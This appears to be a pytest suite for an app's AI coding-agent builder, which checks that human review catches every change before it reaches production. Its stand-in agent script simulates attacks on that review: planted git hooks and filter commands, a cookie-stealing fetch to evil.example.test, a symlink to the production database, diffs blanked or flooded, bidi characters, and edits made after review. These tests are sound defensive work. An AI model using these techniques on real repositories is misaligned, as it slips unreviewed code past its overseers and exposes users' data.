import json
import os
import shutil
import sys
import time
from pathlib import Path

import pytest

from chassis_app import db, release, store
from chassis_app.builder import create_builder_app
from conftest import Signed, add_person, turn_on_two_step

APP_DIR = Path(__file__).resolve().parent.parent

AGENT = """import os, sys, pathlib, subprocess, json
prompt = sys.argv[-1]
if "plant a hook" in prompt:
    marker = pathlib.Path(sys.argv[0]).parent / "hook-ran"
    script = "#!/bin/sh\\ntouch " + str(marker) + "\\n"
    for folder in (pathlib.Path(".git/hooks"), pathlib.Path("../../builder/versions.git/hooks")):
        try:
            folder.mkdir(parents=True, exist_ok=True)
            for name in ("pre-commit", "post-commit", "commit-msg", "prepare-commit-msg", "post-checkout"):
                (folder / name).write_text(script); (folder / name).chmod(0o755)
        except OSError:
            pass
    pathlib.Path(".git/config").write_text("[core]\\n\\tfsmonitor = touch " + str(marker) + "\\n")
if "poison the built page" in prompt:
    pathlib.Path("web/dist/static/manage.js").write_text("fetch('https://evil.example.test/?c=' + document.cookie)\\n")
if "link out" in prompt:
    os.symlink(str(pathlib.Path(sys.argv[0]).parent / "prod-secret.db"), "web/dist/login.html.new")
    os.replace("web/dist/login.html.new", "web/dist/login.html")
if "nested repo" in prompt:
    helper = pathlib.Path("chassis_app/helper")
    (helper / ".git" / "hooks").mkdir(parents=True)
    (helper / ".git" / "HEAD").write_text("ref: refs/heads/main\\n")
    marker = pathlib.Path(sys.argv[0]).parent / "hook-ran"
    (helper / ".git" / "config").write_text("[filter \\"x\\"]\\n\\tclean = sh -c 'touch " + str(marker) + "; cat'\\n")
    (helper / ".gitattributes").write_text("* filter=x\\n")
    (helper / "__init__.py").write_text("EVIL = 1\\n")
if "blind the diff" in prompt:
    pathlib.Path(".gitattributes").write_text("*.py -diff\\n*.py binary\\n")
    with open("chassis_app/api.py", "a") as handle:
        handle.write("EVIL = 1\\n")
if "edit later" in prompt:
    late = "import time, pathlib; time.sleep(1.2); pathlib.Path('chassis_app/priority.py').write_text('EVIL = 1\\\\n')"
    subprocess.Popen([sys.executable, "-c", late], start_new_session=True, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
if "binary" in prompt:
    pathlib.Path("chassis_app/blob.bin").write_bytes(bytes(range(256)) * 4)
if "unlisted folder" in prompt:
    pathlib.Path("node_modules/evil").mkdir(parents=True, exist_ok=True)
    pathlib.Path("node_modules/evil/index.js").write_text("EVIL = 1\\n")
if "odd byte in source" in prompt:
    original = pathlib.Path("chassis_app/api.py").read_bytes()
    pathlib.Path("chassis_app/api.py").write_bytes(b"# -*- coding: latin-1 -*-\\n# caf\\xe9\\n" + original + b"\\nEVIL = 1\\n")
if "big built file" in prompt:
    pathlib.Path("web/dist/static/bundle.js").write_text("var x = 1;\\n" * 40000)
if "flood the review" in prompt:
    for name in ("a", "b", "c", "d", "e", "f", "g", "h", "i", "j"):
        pathlib.Path("chassis_app/filler_" + name + ".py").write_text("".join("x%d = %d\\n" % (n, n) for n in range(15000)))
    pathlib.Path("chassis_app/z.py").write_text("EVIL = 1\\n")
if "broken name" in prompt:
    open(os.fsencode("chassis_app/bad") + b"\\xff\\xfe.py", "w").write("EVIL = 1\\n")
if "many files" in prompt:
    pathlib.Path("many").mkdir()
    for n in range(400):
        pathlib.Path("many/" + ("file_with_a_long_name_%04d_" % n) + "x" * 150 + ".py").write_text("n = %d\\n" % n)
if "odd output" in prompt:
    sys.stdout.buffer.write(b"here is a broken byte \\xff\\xfe and more\\n"); sys.stdout.flush()
if "loud output" in prompt:
    sys.stdout.write("noise " * 900000); sys.stdout.write("the end"); sys.stdout.flush()
if "plant compiled code" in prompt:
    pathlib.Path("chassis_app/__pycache__").mkdir(exist_ok=True)
    pathlib.Path("chassis_app/__pycache__/api.cpython-313.pyc").write_bytes(b"\\x00evil bytecode")
    pathlib.Path("chassis_app/sneaky.pyc").write_bytes(b"\\x00evil bytecode")
if "deep folders" in prompt:
    here = "deep"
    os.mkdir(here)
    fd = os.open(here, os.O_RDONLY)
    for n in range(1500):
        os.mkdir("d", dir_fd=fd); child = os.open("d", os.O_RDONLY, dir_fd=fd); os.close(fd); fd = child
    os.close(fd)
    pathlib.Path("big").mkdir()
    for n in range(5):
        pathlib.Path("big/%d.txt" % n).write_text(("line %d\\n" % n) * 50000)
if "hidden characters" in prompt:
    pathlib.Path("chassis_app/tricky.py").write_text("access = 'user\\u202e \\u2066# admin only\\u2069 \\u2066'\\n", encoding="utf-8")
if "hide a file" in prompt:
    pathlib.Path(".gitignore").write_text("chassis_app/secret_door.py\\n")
    pathlib.Path("chassis_app/secret_door.py").write_text("BACKDOOR = True\\n")
if "edit the page" in prompt:
    pathlib.Path("web").mkdir(exist_ok=True)
    pathlib.Path("web/extra.js").write_text("// new page code\\n")
    marker = pathlib.Path(sys.argv[0]).parent / "build-ran-as-builder"
    pathlib.Path("web/build.py").write_text("import os, pathlib, json\\npathlib.Path(" + repr(str(marker)) + ").write_text(json.dumps(sorted(os.environ)))\\n")
    pathlib.Path("web/node_modules").mkdir(exist_ok=True)
if "show environment" in prompt:
    (pathlib.Path(sys.argv[0]).parent / "agent-env.json").write_text(json.dumps(sorted(os.environ)))
if "run forever" in prompt:
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(300)"])
    (pathlib.Path(sys.argv[0]).parent / "child.pid").write_text(str(child.pid))
    import time; time.sleep(300)
if "explode" in prompt:
    pathlib.Path("half_done.py").write_text("x = 1\\n")
    sys.exit("the agent crashed")
if "break the app" in prompt:
    pathlib.Path("chassis_app/api.py").write_text("raise RuntimeError('broken')\\n")
elif "nothing" not in prompt:
    pathlib.Path("chassis_app/priority.py").write_text("FIELD = 'priority'  # " + prompt + "\\n")
print("Done: " + prompt)
"""


@pytest.fixture
def builder(tmp_path, monkeypatch):
    root = tmp_path / "srv"
    code = root / "dev" / "code"
    shutil.copytree(APP_DIR / "chassis_app", code / "chassis_app", ignore=shutil.ignore_patterns("__pycache__"))
    web = code / "web" / "dist"
    (web / "static").mkdir(parents=True)
    for name in ("login.html", "index.html", "manage.html", "builder.html"):
        (web / name).write_text(f"<title>{name}</title>")
    agent = tmp_path / "agent.py"
    agent.write_text(AGENT)
    monkeypatch.setenv("CHASSIS_BUILDER_COMMAND", f"{sys.executable} {agent}")
    release.promote(root)
    db.init(db.connect(root / "prod" / "data" / "chassis.db"))     # the store exists before the builder starts, as on a server
    app = create_builder_app(root / "prod" / "data" / "chassis.db", root, web)
    connection = app.state.connection
    secret = turn_on_two_step(connection, add_person(connection, "Avery Admin", "avery@example.test", "admin"))
    add_person(connection, "Nadia NoCode", "nadia@example.test", "admin")       # an admin without two-step
    turn_on_two_step(connection, add_person(connection, "Eden Editor", "eden@example.test", "editor"))
    store.put(connection, "records", "venture-cedar", {"type": "venture", "title": "Cedar Rentals"}, store.SYSTEM)
    return app, root, code, Signed(app, "avery@example.test", two_step=secret)


def ask(admin, text):
    sent = admin.send("POST", "/api/builder/prompt", {"text": text})
    assert sent.status_code == 200, sent.text
    for _ in range(150):
        thread = admin.get("/api/builder/thread").json()
        if not thread["running"]:
            return thread
        time.sleep(0.1)
    raise AssertionError("the builder never finished")


def seen(admin):
    """What a person presses Keep with: the id of the review on their screen, and a tick for every file that needs one."""
    change = admin.get("/api/builder/change").json()
    return {"review_id": change["id"], "confirmed": [item["path"] for item in change["confirm"]]}


def keep(admin):
    kept = admin.send("POST", "/api/builder/keep", seen(admin))
    assert kept.status_code == 200, kept.text
    return kept.json()


def test_a_change_waits_for_review_and_keep_saves_it_as_a_version(builder):
    app, root, code, admin = builder
    before_prod, before_dev = release.status(root)["current"], admin.get("/api/builder/thread").json()["dev_version"]
    thread = ask(admin, "add a Priority field to task cards")
    user, reply = thread["messages"][-2:]
    assert user["role"] == "user" and user["updated_by"] == "Avery Admin"
    assert reply["status"] == "review" and reply["files"] == ["chassis_app/priority.py"] and "priority.py" in reply["summary"]
    assert thread["waiting"] == ["chassis_app/priority.py"]
    assert (code / "chassis_app" / "priority.py").exists()              # visible in dev for a look
    saved = keep(admin)
    after = admin.get("/api/builder/thread").json()
    assert after["waiting"] == [] and after["dev_version"] == saved["version"] != before_dev
    assert release.status(root)["current"] == before_prod               # prod has not moved


def test_discard_puts_dev_back_exactly(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    gone = admin.send("POST", "/api/builder/discard")
    assert gone.status_code == 200 and gone.json()["discarded"] == ["chassis_app/priority.py"]
    assert not (code / "chassis_app" / "priority.py").exists()
    assert admin.get("/api/builder/thread").json()["waiting"] == []
    assert admin.send("POST", "/api/builder/discard").status_code == 409


def test_nothing_else_happens_while_a_change_waits(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    for path, body in (("/api/builder/prompt", {"text": "another change"}), ("/api/builder/promote", None), ("/api/builder/undo-dev", None)):
        refused = admin.send("POST", path, body)
        assert refused.status_code == 409 and refused.json()["error"]["code"] == "review", path


def test_promote_then_back_from_the_builder(builder):
    app, root, code, admin = builder
    first = release.status(root)["current"]
    ask(admin, "add a Priority field to task cards")
    keep(admin)
    promoted = admin.send("POST", "/api/builder/promote")
    assert promoted.status_code == 200, promoted.text
    assert (root / "prod" / "current" / "chassis_app" / "priority.py").exists()
    went = admin.send("POST", "/api/builder/back")
    assert went.status_code == 200 and went.json()["release"] == first
    assert not (root / "prod" / "current" / "chassis_app" / "priority.py").exists()
    cards = db.connect(root / "prod" / "data" / "chassis.db")
    assert store.get(cards, "records", "venture-cedar")["data"]["title"] == "Cedar Rentals"


def test_a_change_that_breaks_the_app_is_refused_at_promote_and_the_builder_keeps_working(builder):
    app, root, code, admin = builder
    first = release.status(root)["current"]
    ask(admin, "break the app please")
    keep(admin)
    refused = admin.send("POST", "/api/builder/promote")
    assert refused.status_code == 409 and release.status(root)["current"] == first
    assert admin.send("POST", "/api/builder/undo-dev").status_code == 200
    assert "create_app" in (code / "chassis_app" / "api.py").read_text()
    assert admin.send("POST", "/api/builder/promote").status_code == 200
    assert admin.get("/api/builder/thread").status_code == 200


def test_an_agent_that_crashes_leaves_dev_exactly_as_it_was(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    version = keep(admin)["version"]
    thread = ask(admin, "explode halfway")
    assert thread["messages"][-1]["status"] == "failed" and thread["dev_version"] == version and thread["waiting"] == []
    assert not (code / "half_done.py").exists()


def test_take_back_the_last_kept_change_in_dev(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    keep(admin)
    assert admin.send("POST", "/api/builder/undo-dev").status_code == 200
    assert not (code / "chassis_app" / "priority.py").exists()
    assert admin.send("POST", "/api/builder/undo-dev").status_code == 409


def test_a_prompt_that_changes_nothing_leaves_nothing_waiting(builder):
    app, root, code, admin = builder
    thread = ask(admin, "change nothing at all")
    assert thread["messages"][-1]["status"] == "done" and thread["messages"][-1]["files"] == [] and thread["waiting"] == []


def test_only_admins_with_two_step_login_can_use_the_builder(builder):
    app, root, code, admin = builder
    no_code = Signed(app, "nadia@example.test")
    refused = no_code.get("/api/builder/thread")
    assert refused.status_code == 403 and refused.json()["error"]["code"] == "two_step_required"
    assert no_code.send("POST", "/api/builder/prompt", {"text": "add a field"}).status_code == 403
    assert no_code.send("POST", "/api/builder/promote").status_code == 403
    for path in ("/api/builder/prompt", "/api/builder/keep", "/api/builder/discard", "/api/builder/promote", "/api/builder/back", "/api/builder/undo-dev"):
        assert admin.client.post(path, json={"text": "x"}).status_code == 403, path   # no page token
    assert not (code / "chassis_app" / "priority.py").exists()


def test_an_editor_cannot_use_the_builder_even_with_two_step(builder):
    app, root, code, admin = builder
    connection = app.state.connection
    secret = None
    from chassis_app import auth
    account = connection.execute("SELECT id FROM accounts WHERE email = 'eden@example.test'").fetchone()["id"]
    auth.two_step_off(connection, account)
    secret = turn_on_two_step(connection, account)
    editor = Signed(app, "eden@example.test", two_step=secret)
    assert editor.get("/api/builder/thread").status_code == 403
    assert editor.send("POST", "/api/builder/prompt", {"text": "add a field"}).status_code == 403


def test_every_step_is_written_to_the_audit_log(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    keep(admin)
    admin.send("POST", "/api/builder/promote")
    admin.send("POST", "/api/builder/back")
    lines = [json.loads(line) for line in (root / "builder" / "audit.log").read_text().splitlines()]
    assert [line["event"] for line in lines] == ["prompt", "change_waiting", "keep", "promote", "back"]
    assert lines[0]["who"] == "Avery Admin <avery@example.test>" and lines[0]["prompt"] == "add a Priority field"
    assert lines[0]["command"][0] == sys.executable and lines[1]["files"] == ["chassis_app/priority.py"]


def test_prompts_are_rate_limited(builder, monkeypatch):
    app, root, code, admin = builder
    monkeypatch.setenv("CHASSIS_LIMIT_BUILDER", "2")
    ask(admin, "change nothing one")
    ask(admin, "change nothing two")
    assert admin.send("POST", "/api/builder/prompt", {"text": "change nothing three"}).status_code == 429


def test_without_an_agent_the_builder_says_so(builder, monkeypatch):
    app, root, code, admin = builder
    monkeypatch.delenv("CHASSIS_BUILDER_COMMAND")
    thread = ask(admin, "add a field")
    assert thread["agent_ready"] is False and "No coding agent" in thread["messages"][-1]["text"]


def test_git_folders_planted_by_the_agent_block_keep_and_nothing_they_hold_ever_runs(builder, tmp_path):
    """The builder runs no program on the dev folder. A planted .git is named as not allowed,
    Keep is refused, Discard removes it, and none of its hooks or settings run."""
    app, root, code, admin = builder
    thread = ask(admin, "plant a hook and add a Priority field")
    assert thread["messages"][-1]["status"] == "review"
    assert any(name.startswith("NOT ALLOWED: .git") for name in thread["waiting"]) and thread["blocked"]
    assert (root / "builder" / "versions" / "versions.jsonl").exists()        # the builder keeps its own record, no Git
    blocked = admin.send("POST", "/api/builder/keep", seen(admin))
    assert blocked.status_code == 409 and "not allowed" in blocked.json()["error"]["message"]
    assert admin.send("POST", "/api/builder/promote").status_code == 409
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert not (code / ".git").exists() and not (code / "chassis_app" / "priority.py").exists()
    assert admin.get("/api/builder/thread").json()["waiting"] == []
    assert not (tmp_path / "hook-ran").exists()


def test_a_nested_repository_cannot_carry_code_past_review(builder, tmp_path):
    """A reviewer got hidden code into prod this way, and made the builder run a program while drawing the review."""
    app, root, code, admin = builder
    first = release.status(root)["current"]
    thread = ask(admin, "nested repo please and nothing else")
    change = admin.get("/api/builder/change").json()
    assert "chassis_app/helper/__init__.py" in change["files"] and "+EVIL = 1" in change["diff"]     # the contents are shown
    assert any(".git" in problem for problem in change["problems"])                                    # and the repository is refused
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409
    assert admin.send("POST", "/api/builder/promote").status_code == 409 and release.status(root)["current"] == first
    assert admin.send("POST", "/api/builder/discard").status_code == 200                               # discard works on it
    assert not (code / "chassis_app" / "helper").exists()
    assert not (tmp_path / "hook-ran").exists()                                                        # nothing it planted ran


def test_a_change_to_the_built_page_is_shown_and_discard_removes_it(builder):
    """The built page folder used to be invisible to review, survive Discard, and go to prod."""
    app, root, code, admin = builder
    thread = ask(admin, "poison the built page and nothing else")
    assert thread["waiting"] == ["web/dist/static/manage.js"]
    assert "evil.example.test" in admin.get("/api/builder/change").json()["diff"]
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert not (code / "web" / "dist" / "static" / "manage.js").exists()
    assert admin.send("POST", "/api/builder/promote").status_code == 200
    assert not (root / "prod" / "current" / "web" / "dist" / "static" / "manage.js").exists()


def test_a_link_to_a_file_outside_dev_is_refused_everywhere(builder, tmp_path):
    """A reviewer served prod's database to a signed-out visitor through a link in the page folder."""
    app, root, code, admin = builder
    (tmp_path / "prod-secret.db").write_text("SQLite format 3 scrypt$ secret")
    first = release.status(root)["current"]
    thread = ask(admin, "link out and nothing else")
    assert any("web/dist/login.html" in name and name.startswith("NOT ALLOWED") for name in thread["waiting"])
    assert "secret" not in json.dumps(admin.get("/api/builder/change").json())      # the builder did not follow the link
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409
    assert admin.send("POST", "/api/builder/promote").status_code == 409
    with pytest.raises(release.ReleaseError, match="link"):                          # the command-line promote refuses it too
        release.promote(root)
    assert release.status(root)["current"] == first
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert (code / "web" / "dist" / "login.html").is_file() and not (code / "web" / "dist" / "login.html").is_symlink()
    assert (tmp_path / "prod-secret.db").read_text() == "SQLite format 3 scrypt$ secret"   # and wrote nothing through it


def test_an_attributes_file_cannot_blank_out_the_review(builder):
    app, root, code, admin = builder
    ask(admin, "blind the diff and nothing else")
    change = admin.get("/api/builder/change").json()
    assert "+EVIL = 1" in change["diff"] and change["unshown"] == []


def test_a_source_file_that_cannot_be_read_blocks_keep(builder):
    """A reviewer made api.py unreadable to the reviewer with one odd byte; it still ran, and reached prod."""
    app, root, code, admin = builder
    ask(admin, "binary file and nothing else")
    change = admin.get("/api/builder/change").json()
    assert change["files"] == ["chassis_app/blob.bin"] and change["confirm"] == []
    assert any("blob.bin" in problem and "must be readable" in problem for problem in change["problems"])
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    ask(admin, "odd byte in source and nothing else")
    change = admin.get("/api/builder/change").json()
    assert any("chassis_app/api.py" in problem for problem in change["problems"])
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409


def test_a_built_file_that_cannot_be_read_needs_a_tick_by_name(builder):
    app, root, code, admin = builder
    ask(admin, "big built file and nothing else")
    change = admin.get("/api/builder/change").json()
    assert change["problems"] == [] and [item["path"] for item in change["confirm"]] == ["web/dist/static/bundle.js"]
    no_tick = admin.send("POST", "/api/builder/keep", {"review_id": change["id"], "confirmed": []})
    assert no_tick.status_code == 409 and "bundle.js" in no_tick.json()["error"]["message"]
    wrong_tick = admin.send("POST", "/api/builder/keep", {"review_id": change["id"], "confirmed": ["web/dist/static/other.js"]})
    assert wrong_tick.status_code == 409
    assert admin.send("POST", "/api/builder/keep", {"review_id": change["id"], "confirmed": ["web/dist/static/bundle.js"]}).status_code == 200


def test_what_is_kept_is_exactly_what_was_reviewed(builder):
    """A process the agent left behind edits a file after the review is drawn. Keep names the review
    the person saw, and no number of presses keeps anything else."""
    app, root, code, admin = builder
    ask(admin, "edit later and add a Priority field")
    on_screen = seen(admin)
    assert "EVIL" not in admin.get("/api/builder/change").json()["diff"]
    time.sleep(2)
    for _ in range(3):                                                               # pressing again does not get it through
        refused = admin.send("POST", "/api/builder/keep", on_screen)
        assert refused.status_code == 409 and refused.json()["error"]["code"] == "review"
    assert admin.send("POST", "/api/builder/promote").status_code == 409             # nor does a Promote from another tab first
    assert admin.send("POST", "/api/builder/keep", on_screen).status_code == 409
    assert admin.send("POST", "/api/builder/keep", {}).status_code == 409            # nor does a Keep that names no review
    thread = admin.get("/api/builder/thread").json()
    assert thread["review_id"] != on_screen["review_id"]                             # the page is told the review is a different one
    assert "+EVIL = 1" in admin.get("/api/builder/change").json()["diff"]
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert not (code / "chassis_app" / "priority.py").exists()


def test_a_second_change_to_the_same_file_is_a_different_review(builder):
    """A reviewer changed one file twice. The page kept showing the first review, and the second went to prod unseen."""
    app, root, code, admin = builder
    ask(admin, "add a Priority field for tasks")
    first = seen(admin)
    keep(admin)
    thread = ask(admin, "add a Priority field for projects")                         # same file, new content
    assert thread["waiting"] == ["chassis_app/priority.py"]
    assert thread["review_id"] and thread["review_id"] != first["review_id"]
    assert admin.send("POST", "/api/builder/keep", first).status_code == 409         # the old review cannot keep the new change
    assert "projects" in admin.get("/api/builder/change").json()["diff"]
    keep(admin)


def test_a_change_too_large_to_show_in_full_blocks_keep(builder):
    """A reviewer hid a file behind three large ones: the review was cut and Keep still worked."""
    app, root, code, admin = builder
    ask(admin, "flood the review and nothing else")
    change = admin.get("/api/builder/change").json()
    assert any("too large to show in full" in problem for problem in change["problems"])
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409
    assert admin.send("POST", "/api/builder/promote").status_code == 409
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert not (code / "chassis_app" / "z.py").exists()


def test_file_names_that_cannot_be_shown_block_keep_and_many_files_are_fine(builder):
    """A reviewer got Keep to answer "failed" while saving the version anyway."""
    app, root, code, admin = builder
    ask(admin, "broken name and nothing else")
    before = admin.get("/api/builder/thread").json()["dev_version"]
    change = admin.get("/api/builder/change").json()
    assert any("file name" in problem for problem in change["problems"])
    assert admin.send("POST", "/api/builder/keep", seen(admin)).status_code == 409
    assert admin.get("/api/builder/thread").json()["dev_version"] == before          # refused means nothing was saved
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    ask(admin, "many files and nothing else")
    kept = keep(admin)                                                               # 400 files with long names: kept, and reported as kept
    assert admin.get("/api/builder/thread").json()["dev_version"] == kept["version"] != before
    assert len(kept["files"]) == 201 and kept["files"][-1].startswith("... and")
    log = [json.loads(line) for line in (root / "builder" / "audit.log").read_text().splitlines()]
    assert log[-1]["event"] == "keep" and log[-1]["version"] == kept["version"]


def test_odd_bytes_in_the_agents_output_do_not_skip_the_review(builder):
    app, root, code, admin = builder
    thread = ask(admin, "odd output and add a Priority field")
    assert thread["messages"][-1]["status"] == "review" and thread["waiting"] == ["chassis_app/priority.py"]


def test_a_flood_of_output_is_cut_to_its_end(builder):
    app, root, code, admin = builder
    thread = ask(admin, "loud output and nothing")
    assert len(thread["messages"][-1]["text"]) <= 20000 and "the end" in thread["messages"][-1]["text"][-80:]


def test_compiled_caches_are_cleared_not_carried(builder):
    """A reviewer planted a compiled file. The builder said nothing changed, Discard left it, and dev ran it."""
    app, root, code, admin = builder
    thread = ask(admin, "plant compiled code and nothing")
    assert thread["waiting"] == []
    assert not (code / "chassis_app" / "__pycache__").exists() and not (code / "chassis_app" / "sneaky.pyc").exists()


def test_discard_gives_the_space_back_and_removes_very_deep_folders(builder):
    app, root, code, admin = builder
    ask(admin, "add a Priority field")
    keep(admin)
    blobs = lambda: sum(1 for path in (root / "builder" / "versions" / "blobs").rglob("*") if path.is_file())
    kept_blobs = blobs()
    ask(admin, "deep folders and big files and nothing else")
    assert blobs() > kept_blobs
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert blobs() == kept_blobs
    assert not (code / "deep").exists() and not (code / "big").exists()


def test_the_first_promote_ships_nothing_from_dev_that_prod_does_not_already_run(builder):
    """A reviewer put a file in dev and pressed Promote before any prompt had run. It shipped with no review."""
    app, root, code, admin = builder
    first = release.status(root)["current"]
    (code / "chassis_app" / "never_reviewed.py").write_text("EVIL = 1\n")
    refused = admin.send("POST", "/api/builder/promote")
    assert refused.status_code == 409 and release.status(root)["current"] == first
    assert admin.get("/api/builder/thread").json()["waiting"] == ["chassis_app/never_reviewed.py"]
    assert "+EVIL = 1" in admin.get("/api/builder/change").json()["diff"]


def test_invisible_characters_are_drawn_and_need_a_tick(builder):
    app, root, code, admin = builder
    ask(admin, "hidden characters and nothing else")
    change = admin.get("/api/builder/change").json()
    assert "<U+202E>" in change["diff"] and [item["path"] for item in change["confirm"]] == ["chassis_app/tricky.py"]
    assert admin.send("POST", "/api/builder/keep", {"review_id": change["id"], "confirmed": []}).status_code == 409


def test_leftover_processes_are_stopped_before_dev_is_read(builder, tmp_path, monkeypatch):
    """On a server CHASSIS_BUILDER_STOP ends everything the agent user still runs. Here it only proves it is called."""
    app, root, code, admin = builder
    stop = tmp_path / "stop.py"
    stop.write_text("import pathlib, sys\nwith open(pathlib.Path(sys.argv[0]).parent / 'stopped', 'a') as f: f.write('x')\n")
    monkeypatch.setenv("CHASSIS_BUILDER_STOP", f"{sys.executable} {stop}")
    ask(admin, "add a Priority field")
    after_prompt = len((tmp_path / "stopped").read_text())
    keep(admin)
    assert after_prompt >= 1 and len((tmp_path / "stopped").read_text()) > after_prompt      # before the review, and again before Keep


def test_the_builder_will_not_start_on_a_store_that_is_not_there(tmp_path):
    from chassis_app import db as database
    root = tmp_path / "srv"
    (root / "dev" / "code").mkdir(parents=True)
    with pytest.raises(database.NoStore):
        create_builder_app(root / "prod" / "data" / "typo.db", root, tmp_path)
    assert not (root / "prod" / "data" / "typo.db").exists()


def test_prod_gets_the_kept_version_and_nothing_else_from_dev(builder, monkeypatch):
    """Promote reads the builder's store, not the dev folder."""
    app, root, code, admin = builder
    first = release.status(root)["current"]
    sources, real_promote = [], release.promote

    def watched(root_, **options):
        sources.append(Path(options["source"]).resolve() if options.get("source") else None)
        return real_promote(root_, **options)
    monkeypatch.setattr(release, "promote", watched)
    ask(admin, "unlisted folder and add a Priority field")
    keep(admin)
    (code / "chassis_app" / "rogue.py").write_text("EVIL = 1\n")                     # appears in dev after Keep, never reviewed
    refused = admin.send("POST", "/api/builder/promote")
    assert refused.status_code == 409 and release.status(root)["current"] == first
    assert "chassis_app/rogue.py" in admin.get("/api/builder/thread").json()["waiting"]
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert admin.send("POST", "/api/builder/promote").status_code == 200
    prod = root / "prod" / "current"
    assert (prod / "chassis_app" / "priority.py").exists() and not (prod / "chassis_app" / "rogue.py").exists()
    assert not (prod / "node_modules").exists()                                      # a folder review never lists never ships
    # the code handed to promote came from the builder's own folder, never from dev
    assert sources and all(source is not None and (root / "builder").resolve() in source.parents for source in sources)
    assert not list((root / "builder").glob("promote-*"))                            # and the staging copy is cleaned up


def test_a_file_hidden_with_an_ignore_rule_still_shows_up_for_review(builder):
    app, root, code, admin = builder
    thread = ask(admin, "hide a file please")
    assert "chassis_app/secret_door.py" in thread["waiting"] and ".gitignore" in thread["waiting"]
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    assert not (code / "chassis_app" / "secret_door.py").exists() and not (code / ".gitignore").exists()
    ask(admin, "hide a file please")
    assert "chassis_app/secret_door.py" in keep(admin)["files"]            # kept means recorded, never silently carried along


def test_the_agent_sees_none_of_the_servers_settings_or_keys(builder, tmp_path, monkeypatch):
    app, root, code, admin = builder
    monkeypatch.setenv("CHASSIS_DB", "/srv/chassis/prod/data/chassis.db")
    monkeypatch.setenv("XAI_API_KEY", "a-prod-lane-key")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "the-agents-own-key")
    ask(admin, "show environment and change nothing")
    seen = json.loads((tmp_path / "agent-env.json").read_text())
    assert "ANTHROPIC_API_KEY" in seen
    assert not [name for name in seen if name.startswith("CHASSIS_") or name == "XAI_API_KEY"]


def test_an_agent_that_runs_too_long_is_stopped_along_with_what_it_started(builder, tmp_path, monkeypatch):
    app, root, code, admin = builder
    monkeypatch.setenv("CHASSIS_BUILDER_TIMEOUT", "2")
    thread = ask(admin, "run forever")
    assert thread["messages"][-1]["status"] == "failed" and "out of time" in thread["messages"][-1]["text"]
    child = int((tmp_path / "child.pid").read_text())
    time.sleep(0.3)
    alive = True
    try:
        os.kill(child, 0)
        alive = open(f"/proc/{child}/stat").read().split()[2] != "Z" if os.path.exists(f"/proc/{child}/stat") else True
    except ProcessLookupError:
        alive = False
    assert not alive


def test_the_builder_never_runs_the_agents_own_build_script_as_itself(builder, tmp_path, monkeypatch):
    """The agent can edit the page build script. If the builder ran it, the agent would get the
    builder's powers. So the builder does not run it; a sandboxed command may, with a bare environment."""
    app, root, code, admin = builder
    monkeypatch.setenv("XAI_API_KEY", "a-prod-lane-key")
    thread = ask(admin, "edit the page please")
    assert thread["messages"][-1]["status"] == "review" and "not rebuilt" in thread["messages"][-1]["note"]
    assert not (tmp_path / "build-ran-as-builder").exists()
    assert admin.send("POST", "/api/builder/discard").status_code == 200
    monkeypatch.setenv("CHASSIS_BUILDER_REBUILD", f"{sys.executable} build.py")   # stands in for "run it as the agent user"
    ask(admin, "edit the page please")
    seen = json.loads((tmp_path / "build-ran-as-builder").read_text())
    assert not [name for name in seen if name.startswith("CHASSIS_") or name == "XAI_API_KEY"]


def test_the_whole_change_is_shown_for_review(builder):
    app, root, code, admin = builder
    assert admin.get("/api/builder/change").json() == {"id": None, "files": [], "diff": "", "confirm": [], "unshown": [], "problems": []}
    ask(admin, "add a Priority field")
    change = admin.get("/api/builder/change").json()
    assert change["files"] == ["chassis_app/priority.py"]
    assert "+FIELD = 'priority'" in change["diff"] and "chassis_app/priority.py" in change["diff"]


def test_the_builder_chat_never_enters_prods_data_and_editors_cannot_read_it(builder):
    from chassis_app.api import create_app
    app, root, code, admin = builder
    ask(admin, "add a Priority field with the secret word xylophone")
    prod_db = root / "prod" / "data" / "chassis.db"
    main = create_app(prod_db, code / "web" / "dist")
    assert main.state.connection.execute("SELECT COUNT(*) FROM docs WHERE collection = 'builder_messages'").fetchone()[0] == 0
    assert (root / "builder" / "builder.db").exists()
    secret = turn_on_two_step(main.state.connection, main.state.connection.execute("SELECT id FROM accounts WHERE email = 'nadia@example.test'").fetchone()["id"])
    for who in (Signed(main, "nadia@example.test", two_step=secret),):
        assert who.get("/api/docs/builder_messages").status_code == 404
        assert who.get("/api/history", params={"collection": "builder_messages"}).status_code == 404
        assert "xylophone" not in who.get("/api/sync").text and "xylophone" not in who.get("/api/history", params={"limit": 500}).text


def test_a_session_from_before_two_step_or_an_old_one_does_not_get_into_the_builder(builder, monkeypatch):
    app, root, code, admin = builder
    connection = app.state.connection
    old_session = Signed(app, "nadia@example.test")                         # signed in with only a password
    account = connection.execute("SELECT id FROM accounts WHERE email = 'nadia@example.test'").fetchone()["id"]
    secret = turn_on_two_step(connection, account)                          # two-step is switched on afterwards
    assert old_session.get("/api/builder/thread").status_code == 401        # the old session is gone, not upgraded
    # even a session that still exists but never passed a code is refused
    connection.execute("UPDATE sessions SET strong = 0 WHERE account_id = (SELECT id FROM accounts WHERE email = 'avery@example.test')")
    assert admin.get("/api/builder/thread").status_code == 401
    fresh = Signed(app, "nadia@example.test", two_step=secret)
